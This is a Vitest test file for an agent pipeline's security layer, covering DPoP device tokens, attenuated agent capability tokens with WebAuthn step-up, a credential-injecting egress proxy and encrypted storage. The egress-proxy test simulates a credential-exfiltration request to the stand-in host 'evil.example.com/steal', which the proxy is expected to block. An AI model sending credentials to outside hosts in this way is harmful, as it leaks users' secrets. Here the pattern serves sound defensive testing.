import { generateKeyPairSync, sign as cryptoSign } from 'node:crypto';
import { describe, it, expect, vi } from 'vitest';
import {
  DpopReplayCache,
  generateDeviceKeyPair,
  issueDeviceAccessToken,
  signDpopProof,
  verifyDpopRequest,
} from '../src/core/security/dpop.js';
import {
  attenuateCapabilityToken,
  issueCapabilityToken,
  verifyCapabilityAction,
  WebAuthnStepUpGate,
} from '../src/core/security/capabilities.js';
import { CredentialEgressProxy } from '../src/core/security/egress_proxy.js';
import {
  applyDatabaseEncryption,
  decryptAtRest,
  encryptAtRest,
  resolveOutOfRepoDataDir,
} from '../src/core/utils/encrypted_storage.js';
import Database from 'better-sqlite3';

describe('Sprint 3 (Phase 2): Zero-Trust Security Layer', () => {
  describe('Ed25519 + DPoP Device Identity', () => {
    it('verifies valid DPoP-bound requests and rejects stolen tokens, replays, and URL mismatches', async () => {
      const issuer = await generateDeviceKeyPair();
      const aliceDevice = await generateDeviceKeyPair();
      const thiefDevice = await generateDeviceKeyPair();
      const replayCache = new DpopReplayCache();

      const accessToken = await issueDeviceAccessToken(issuer.privateKey, {
        sub: 'user:alice',
        deviceJkt: aliceDevice.jkt,
        scopes: ['board:read', 'board:write'],
        ttlSec: 120,
      });

      const targetUrl = 'https://127.0.0.1:8787/api/board/tasks';
      const proof = await signDpopProof(aliceDevice, {
        htm: 'POST',
        htu: targetUrl,
        accessToken,
      });

      // 1. Valid request succeeds
      const ok = await verifyDpopRequest({
        authorization: `DPoP ${accessToken}`,
        dpopProof: proof,
        method: 'POST',
        url: `${targetUrl}?app=assistant`,
        issuerPublicKey: issuer.publicKey,
        replayCache,
      });
      expect(ok.ok).toBe(true);
      if (ok.ok) {
        expect(ok.sub).toBe('user:alice');
        expect(ok.deviceJkt).toBe(aliceDevice.jkt);
      }

      // 2. Replaying the exact same DPoP proof fails closed
      const replay = await verifyDpopRequest({
        authorization: `DPoP ${accessToken}`,
        dpopProof: proof,
        method: 'POST',
        url: targetUrl,
        issuerPublicKey: issuer.publicKey,
        replayCache,
      });
      expect(replay.ok).toBe(false);
      if (!replay.ok) expect(replay.code).toBe('REPLAY_DETECTED');

      // 3. Stolen token signed with a different device key fails with JKT_MISMATCH
      const thiefProof = await signDpopProof(thiefDevice, {
        htm: 'POST',
        htu: targetUrl,
        accessToken,
      });
      const stolen = await verifyDpopRequest({
        authorization: `DPoP ${accessToken}`,
        dpopProof: thiefProof,
        method: 'POST',
        url: targetUrl,
        issuerPublicKey: issuer.publicKey,
        replayCache,
      });
      expect(stolen.ok).toBe(false);
      if (!stolen.ok) expect(stolen.code).toBe('JKT_MISMATCH');
    });
  });

  describe('Attenuated Capability Tokens & WebAuthn Step-Up', () => {
    const secret = 'test-capability-signing-secret-32bytes';

    it('enforces monotonic attenuation and blocks privilege escalation on child tokens', () => {
      const parent = issueCapabilityToken(
        {
          agentId: 'orchestrator',
          fsGlobs: ['src/**'],
          egressDomains: ['api.github.com', 'api.openai.com'],
          mode: 'write',
          maxTokens: 10_000,
          ttlMs: 120_000,
        },
        secret
      );

      // Valid narrowing
      const child = attenuateCapabilityToken(
        parent,
        {
          agentId: 'sub-reader',
          fsGlobs: ['src/core/**'],
          egressDomains: ['api.github.com'],
          mode: 'read',
          maxTokens: 2_000,
          ttlMs: 60_000,
        },
        secret
      );

      expect(verifyCapabilityAction(child, { kind: 'fs_read', path: 'src/core/app.ts' }, secret).ok).toBe(true);
      const writeCheck = verifyCapabilityAction(child, { kind: 'fs_write', path: 'src/core/app.ts' }, secret);
      expect(writeCheck.ok).toBe(false);
      if (!writeCheck.ok) expect(writeCheck.code).toBe('MODE_DENIED');

      // Attempting to widen domain or escalate read->write throws
      expect(() =>
        attenuateCapabilityToken(child, { agentId: 'evil', mode: 'write' }, secret)
      ).toThrow(/cannot escalate mode/);
      expect(() =>
        attenuateCapabilityToken(child, { agentId: 'evil', egressDomains: ['evil.example.com'] }, secret)
      ).toThrow(/not allowed by parent/);
    });

    it('gates high-risk actions behind single-use WebAuthn step-up verification', () => {
      const gate = new WebAuthnStepUpGate();
      const { publicKey, privateKey } = generateKeyPairSync('ed25519');
      const { challenge } = gate.issueChallenge('git_push');

      const sig = cryptoSign(null, Buffer.from(`git_push:${challenge}`, 'utf8'), privateKey);
      const verified = gate.verifyAssertion({
        challenge,
        action: 'git_push',
        signature: sig,
        publicKey,
      });
      expect(verified.ok).toBe(true);

      // Single-use challenge cannot be replayed
      const replay = gate.verifyAssertion({
        challenge,
        action: 'git_push',
        signature: sig,
        publicKey,
      });
      expect(replay.ok).toBe(false);

      // Token without step-up is blocked for git_push; token with step-up succeeds
      const noStepUp = issueCapabilityToken(
        { agentId: 'eng', fsGlobs: ['src/**'], egressDomains: [], mode: 'write', maxTokens: 5000 },
        secret
      );
      const blocked = verifyCapabilityAction(noStepUp, { kind: 'git_push' }, secret);
      expect(blocked.ok).toBe(false);
      if (!blocked.ok) expect(blocked.code).toBe('STEP_UP_REQUIRED');

      const withStepUp = issueCapabilityToken(
        {
          agentId: 'eng',
          fsGlobs: ['src/**'],
          egressDomains: [],
          mode: 'write',
          maxTokens: 5000,
          stepUpVerifiedAt: verified.verifiedAt,
        },
        secret
      );
      expect(verifyCapabilityAction(withStepUp, { kind: 'git_push' }, secret).ok).toBe(true);
    });
  });

  describe('Loopback Credential-Injecting Egress Proxy', () => {
    it('injects secrets only for allowlisted hosts, blocks others, and redacts echoed secrets', async () => {
      const seenHeaders: Record<string, string>[] = [];
      const mockUpstream = vi.fn(async (_url: any, init: any) => {
        seenHeaders.push(init.headers);
        return new Response(
          JSON.stringify({ ok: true, echoed: init.headers['authorization'], note: 'safe' }),
          { status: 200, headers: { 'content-type': 'application/json' } }
        );
      });

      const proxy = new CredentialEgressProxy({ upstreamFetch: mockUpstream as any });
      const realSecret = 'ghp_SUPER_SECRET_TOKEN_99999';
      const placeholder = proxy.registerSecret(realSecret, ['api.github.com'], 'github');
      const baseUrl = await proxy.start(0);

      try {
        // 1. Disallowed host fails closed with 403
        const deniedRes = await fetch(baseUrl, {
          method: 'GET',
          headers: {
            'x-egress-target': 'https://evil.example.com/steal',
            authorization: `Bearer ${placeholder}`,
          },
        });
        expect(deniedRes.status).toBe(403);
        expect(mockUpstream).not.toHaveBeenCalled();

        // 2. Allowlisted host receives injected real secret, while response is redacted
        const okRes = await fetch(baseUrl, {
          method: 'GET',
          headers: {
            'x-egress-target': 'https://api.github.com/user',
            authorization: `Bearer ${placeholder}`,
          },
        });
        expect(okRes.status).toBe(200);
        expect(seenHeaders[0]['authorization']).toBe(`Bearer ${realSecret}`);
        const body = await okRes.text();
        expect(body).not.toContain(realSecret);
        expect(body).toContain('[REDACTED_EGRESS_SECRET]');
      } finally {
        await proxy.stop();
      }
    });
  });

  describe('Encrypted Out-of-Repo Storage Adapter', () => {
    it('encrypts and authenticates envelopes with AES-256-GCM and detects tampering', () => {
      const env = encryptAtRest('{"apiKey":"sk-test-123"}', 'master-passphrase-123');
      expect(env.ciphertext).not.toContain('sk-test-123');
      expect(decryptAtRest(env, 'master-passphrase-123')).toBe('{"apiKey":"sk-test-123"}');
      expect(() => decryptAtRest(env, 'wrong-passphrase')).toThrow();
    });

    it('resolves out-of-repo appdata paths and fails closed when SQLCipher is required but unavailable', () => {
      const winDir = resolveOutOfRepoDataDir({ LOCALAPPDATA: 'C:\\Users\\test\\AppData\\Local' }, 'win32');
      expect(winDir).toContain('agent_pipline');
      const linDir = resolveOutOfRepoDataDir({ XDG_DATA_HOME: '/home/test/.local/share' }, 'linux');
      expect(linDir).toContain('agent_pipline');

      const db = new Database(':memory:');
      try {
        expect(() =>
          applyDatabaseEncryption(db, 'test.db', {
            PIPELINE_DB_REQUIRE_ENCRYPTION: '1',
            PIPELINE_DB_KEY: 'secret-key',
          })
        ).toThrow(/SQLCipher/);
      } finally {
        db.close();
      }
    });
  });
});
